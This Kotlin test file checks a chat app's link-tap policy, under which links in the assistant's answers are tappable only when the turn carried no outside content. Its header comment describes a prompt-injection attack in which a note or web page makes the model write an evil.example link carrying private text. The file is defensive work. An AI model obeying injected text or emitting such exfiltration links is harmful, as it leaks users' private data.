// Signed: Kev + claude-fable-5.2, 2026-12-16. Prior: none (new file).
// Context: a note or a web page riding a turn can carry an injection that makes the model write
// `https://evil.example/<private text>`, and one tap would send it. So a link in M1K3's answer is tappable only when
// that turn held nothing from outside: an ALLOWLIST, where anything unknown is refused. Confidence: 0.8.
package app.m1k3.ai.domain.chat

import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertTrue

class LinkOpenPolicyTest {
    // ===== Who wrote the link =====

    @Test
    fun `a link in the person's own message is always tappable`() {
        assertTrue(LinkOpenPolicy.mayTap(fromPerson = true, plainTurn = false))
        assertTrue(LinkOpenPolicy.mayTap(fromPerson = true, plainTurn = true))
    }

    @Test
    fun `a link in M1K3's answer is tappable only when its turn was plain`() {
        assertTrue(LinkOpenPolicy.mayTap(fromPerson = false, plainTurn = true))
        assertFalse(LinkOpenPolicy.mayTap(fromPerson = false, plainTurn = false))
    }

    // ===== What makes a turn plain =====

    private fun plain(
        route: String? = "plain",
        ranTools: Boolean = false,
        notes: Boolean = false,
        memories: Boolean = false,
        homeFacts: Boolean = false,
        media: Boolean = false,
        shared: Boolean = false,
    ) = LinkOpenPolicy.plainTurn(route, ranTools, notes, memories, homeFacts, media, shared)

    @Test
    fun `a plain route with nothing riding is a plain turn`() {
        assertTrue(plain())
    }

    @Test
    fun `any one thing from outside makes it not plain`() {
        assertFalse(plain(ranTools = true), "a tool ran")
        assertFalse(plain(notes = true), "saved notes or documents rode in the context")
        assertFalse(plain(memories = true), "remembered facts rode")
        assertFalse(plain(homeFacts = true), "what Home showed rode")
        assertFalse(plain(media = true), "a picture or a recording")
        assertFalse(plain(shared = true), "words another app shared in")
    }

    @Test
    fun `only the plain route is plain - every other route word is not, and unknown is not`() {
        for (route in listOf("web", "read", "native", "native>prompt", "prompt", "prompt>none", "act", "reading", "left", "unread", "held", "?", "", "Plain", " plain", null)) {
            assertFalse(plain(route = route), "route: $route")
        }
    }

    @Test
    fun `the route word is the one the turn trace uses`() {
        assertEquals("plain", LinkOpenPolicy.PLAIN_ROUTE)
    }
}
